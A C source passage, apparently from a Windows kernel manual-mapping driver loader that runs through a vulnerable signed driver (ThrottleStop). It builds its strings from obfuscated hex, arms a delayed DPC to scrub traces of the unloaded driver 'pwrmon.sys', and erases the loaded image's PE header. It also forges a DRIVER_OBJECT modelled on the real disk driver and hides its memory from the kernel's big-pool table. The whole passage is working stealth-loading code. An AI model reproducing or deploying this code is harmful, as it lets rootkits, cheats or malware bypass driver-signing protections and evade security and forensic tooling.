        if (rd16(opt) != 0x20B) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE203; goto finish; }

        tail = alloc_base + aligned_img;

        // registry path + fallback driver name strings in the tail, before TAIL_CTX
        {
            char rp_a[32], rp_b[32], dn[32];
            u16* rbuf = (u16*)(tail + 0x00);
            u16* nbuf = (u16*)(tail + 0x80);
            u32 rlen = 0;
            mkstr(rp_a, 0x727473696765525CULL, 0x6E696863614D5C79ULL, 0x6D65747379535C65ULL, 0x746E65727275435CULL);
            mkstr(rp_b, 0x536C6F72746E6F43ULL, 0x69767265535C7465ULL, 0x657079685C736563ULL, 0x0000000070616D72ULL);
            for (i = 0; i < 32; i++) rbuf[i] = (u16)(u8)rp_a[i];
            for (i = 0; i < 32; i++) rbuf[32 + i] = (u16)(u8)rp_b[i];
            while (rlen < 64 && rbuf[rlen]) rlen++;
            mkstr(dn, 0x5C7265766972445CULL, 0x70616D7265707968ULL, 0, 0); // \Driver\hypermap
            for (i = 0; i < 32; i++) nbuf[i] = (u16)(u8)dn[i];
        }

        // stage DPC blob and arm it for 10s (fires after ThrottleStop is unloaded)
        memset((void*)(tail + TAIL_CTX), 0, 0x200);
        if (dpc_user && dpc_size >= 16 && dpc_size <= 0x1d00 && dpc_off < dpc_size) {
            if (ac) do_stac();
            memcpy((void*)(tail + TAIL_CODE), (const void*)dpc_user, (size_t)dpc_size);
            if (ac) do_clac();
            scrub_flags |= LP_SCRUB_DPC_BLOB_COPY;
        }
        if ((scrub_flags & LP_SCRUB_DPC_BLOB_COPY) &&
            unloaded_va >= nt_base && unloaded_va + 8 <= nt_base + nt_size) {
            char n_it[32], n_id[32], n_st[32];
            u64 f_it, f_id, f_st;
            mkstr(n_it, 0x616974696E49654BULL, 0x656D6954657A696CULL, 0x0000000000000072ULL, 0);
            mkstr(n_id, 0x616974696E49654BULL, 0x00637044657A696CULL, 0, 0);
            mkstr(n_st, 0x6D6954746553654BULL, 0x0000000000007265ULL, 0, 0);
            f_it = get_exp(&sec, nt_base, n_it);
            f_id = get_exp(&sec, nt_base, n_id);
            f_st = get_exp(&sec, nt_base, n_st);
            if (f_it && f_id && f_st) {
                DPC_CTX* c = (DPC_CTX*)(tail + TAIL_CTX);
                u16 suffix_a[16] = {'p','w','r','m','o','n','.','s','y','s',0};
                u64 timer = tail + TAIL_TIMER;
                u64 dpc   = tail + TAIL_DPC;
                u64 dpc_fn = tail + TAIL_CODE + dpc_off;
                typedef void (*init_timer_t)(u64);
                typedef void (*init_dpc_t)(u64, u64, u64);
                typedef u8   (*set_timer_t)(u64, s64, u64);
                c->unloaded_va = unloaded_va;
                for (i = 0; i < 24; i++) c->name[i] = 0;
                for (i = 0; i < 16; i++) c->name[i] = (u8)suffix_a[i];
                c->miv = sec.miv;
                ((init_timer_t)f_it)(timer);
                ((init_dpc_t)f_id)(dpc, dpc_fn, (u64)c);
                { s64 due = -(s64)10 * 1000 * 10000; // 10s relative (100ns units)
                  ((set_timer_t)f_st)(timer, due, dpc); }
                scrub_flags |= LP_SCRUB_DPC_ARMED;
            } else {
                scrub_flags |= LP_SCRUB_DPC_SKIPPED;
            }
        } else {
            scrub_flags |= LP_SCRUB_DPC_SKIPPED;
        }

        // relocations
        {
            u64 detail = 0;
            if (do_relocs(alloc_base, opt, image_size, &detail) != 0) {
                ret = LP_STATUS_RELOC_ERROR;
                diag_local[LP_DIAG_EXTRA] = detail;
                goto finish;
            }
        }

        // imports
        {
            u32 ir = fix_imports(&sec, nt_base, hal_base, alloc_base, image_size, diag_local);
            if (ir != LP_STATUS_OK) { ret = ir; goto finish; }
        }

        // erase PE header
        {
            u32 hdrsz = rd32(opt + 0x3C);
            if (!hdrsz || hdrsz > image_size) hdrsz = 0x1000;
            if (hdrsz > 0x2000) hdrsz = 0x2000;
            memset((void*)alloc_base, 0, hdrsz);
        }

        // fake DRIVER_OBJECT: real header/type index, DriverExtension + DriverSection
        // stubs, valid RegistryPath. falls back to IoCreateDriver then raw call.
        {
            typedef struct _USTR_OBJ { u16 Length; u16 MaximumLength; u32 pad; u16* Buffer; } USTR_OBJ;
            typedef s32 (*obref_t)(u64, u32, u64, u32, u64, u32, u64, u64*);
            typedef void (*deref_t)(u64);
            typedef u32 (*entry_t)(u64, u64);
            u64 fake_obj = 0, real_obj = 0;
            char n_iot[32], n_obr[32], n_obd[32];
            mkstr(n_iot, 0x7265766972446f49ULL, 0x79547463656a624fULL, 0x0000000000006570ULL, 0);
            mkstr(n_obr, 0x657265666552624fULL, 0x63656a624f65636eULL, 0x656d614e794274ULL, 0);
            mkstr(n_obd, 0x666572654466624fULL, 0x624f65636e657265ULL, 0x000000007463656aULL, 0);
            {
                u64 f_obr = get_exp(&sec, nt_base, n_obr);
                u64 f_obd = get_exp(&sec, nt_base, n_obd);
                u64 iot_var = get_exp(&sec, nt_base, n_iot);
                if (f_obr && f_obd && iot_var && range_ok(&sec, iot_var, 8)) {
                    u64 obj_type = rd64(iot_var);
                    u16 dname[13] = {'\\','D','r','i','v','e','r','\\','d','i','s','k',0};
                    USTR_OBJ us;
                    s32 st;
                    us.Length = 24; us.MaximumLength = 26; us.pad = 0; us.Buffer = dname;
                    st = ((obref_t)f_obr)((u64)&us, 0x40 /*OBJ_CASE_INSENSITIVE*/, 0, 0,
                                          obj_type, 0 /*KernelMode*/, 0, &real_obj);
                    if (st >= 0 && is_kva(real_obj) && range_ok(&sec, real_obj - 0x30, 0x40)) {
                        u64 real_hdr = real_obj - 0x30;
                        u8 rti = *(volatile u8*)(real_hdr + 0x18);
                        if (rti) {
                            u64 fa = ((alloc_t)f_alloc)(0x200 /*NonPagedPoolNx*/, 0x250, (u32)LOADER_POOL_TAG);
                            if (is_kva(fa)) {
                                u64 hdr = fa + 0x20;
                                u64 ext = fa + 0x1a0;
                                u64 sentry = fa + 0x1d0;
                                u8 ti;
                                memset((void*)fa, 0, 0x250);
                                wr64(hdr + 0x00, 0x1000);
                                wr64(hdr + 0x08, 0);
                                wr64(hdr + 0x10, 0);
                                ti = (u8)(rti ^ (u8)((real_hdr >> 8) & 0xFF) ^ (u8)((hdr >> 8) & 0xFF));
                                *(volatile u8*)(hdr + 0x18) = ti;
                                *(volatile u8*)(hdr + 0x1A) = 0x02; // InfoMask: NameInfo present
                                fake_obj = fa + 0x50;
                                *(volatile u16*)(fake_obj + 0x00) = 4;     // IO_TYPE_DRIVER
                                *(volatile u16*)(fake_obj + 0x02) = 0x150; // sizeof(DRIVER_OBJECT)
                                wr64(fake_obj + 0x18, alloc_base);          // DriverStart
                                wr64(fake_obj + 0x20, image_size);          // DriverSize
                                wr64(fake_obj + 0x28, sentry);              // DriverSection
                                wr64(fake_obj + 0x30, ext);                 // DriverExtension
                                wr64(fake_obj + 0x58, alloc_base + entry_rva); // DriverInit
                                // DRIVER_EXTENSION { DriverObject, AddDevice, ServiceKeyName }
                                wr64(ext + 0x00, fake_obj);
                                // minimal KLDR_DATA_TABLE_ENTRY for DriverSection users
                                wr64(sentry + 0x30, alloc_base);
                                wr64(sentry + 0x38, alloc_base + entry_rva);
                                *(volatile u32*)(sentry + 0x40) = (u32)image_size;
                            }
                        }
                    }
                    if (is_kva(real_obj)) ((deref_t)f_obd)(real_obj);
                }
            }
            if (fake_obj) {
                USTR* reg_us = (USTR*)(tail + 0xC0);
                u16* rbuf = (u16*)(tail + 0x00);
                u32 rlen = 0;
                while (rlen < 64 && rbuf[rlen]) rlen++;
                reg_us->Length = (u16)(rlen * 2);
                reg_us->MaximumLength = (u16)((rlen + 1) * 2);
                reg_us->Buffer = rbuf;
                driver_status = (u64)((entry_t)(alloc_base + entry_rva))(fake_obj, (u64)reg_us);
                diag_local[LP_DIAG_ENTRY_METHOD] = 1;
            } else {
                char n_io[32];
                u64 f_io;
                mkstr(n_io, 0x6574616572436F49ULL, 0x0000726576697244ULL, 0, 0);
                f_io = get_exp(&sec, nt_base, n_io);
                if (f_io) {
                    typedef u32 (*io_create_driver_t)(u64, u64);
                    USTR* dn_us = (USTR*)(tail + 0xD0);
                    u16* nbuf = (u16*)(tail + 0x80);
                    u32 nlen = 0;
                    while (nlen < 32 && nbuf[nlen]) nlen++;
                    dn_us->Length = (u16)(nlen * 2);
                    dn_us->MaximumLength = (u16)((nlen + 1) * 2);
                    dn_us->Buffer = nbuf;
                    driver_status = (u64)((io_create_driver_t)f_io)(alloc_base + entry_rva, (u64)dn_us);
                    diag_local[LP_DIAG_ENTRY_METHOD] = 2;
                } else {
                    driver_status = (u64)((entry_t)(alloc_base + entry_rva))(0, 0);
                    diag_local[LP_DIAG_ENTRY_METHOD] = 3;
                }
            }
        }
    }

finish:
    {
        u64 verify = 0;
        u64 bpool = 0;
        if (alloc_base && ret == LP_STATUS_OK) {
            u8 allz = 1;
            u32 k;
            for (k = 0; k < 16; k++) if (*(volatile u8*)(alloc_base + k)) allz = 0;
            if (allz) verify = LP_VERIFY_MAGIC;
            bpool = hide_bigpool(&sec, nt_base, nt_size, poolbig_table_va, poolbig_size_va,
                                 poolbig_stride, alloc_base, total_alloc);
            if (lp_p->poolbig_cand_count) {
                u64 c = lp_p->poolbig_cand_count;
                u64 j;
                if (c > 8) c = 8;
                for (j = 0; j < c; j++) {
                    u32 r;
                    if (bpool == 1 || bpool == 2) break;
                    r = hide_bigpool(&sec, nt_base, nt_size,
                                     lp_p->poolbig_cand[j * 2], lp_p->poolbig_cand[j * 2 + 1],
                                     poolbig_stride, alloc_base, total_alloc);
                    if (r == 1 || r == 2) bpool = r;
                    else if (bpool == 0 && r != 0) bpool = r;
                }
            }
        }
        lp_p->verify_marker = verify;
        lp_p->bigpool_status = bpool;
    }
    lp_p->alloc_base = alloc_base;
    lp_p->status = ret;
    lp_p->driver_status = driver_status;
    lp_p->scrub_status = scrub_flags;
    lp_p->alloc_total = alloc_size_out;
    for (i = 0; i < 12; i++) lp_p->diag[i] = diag_local[i];
    write_back(p, lp_p, ac);
    return (ret == LP_STATUS_OK) ? 0 : 0xC0000001;
}
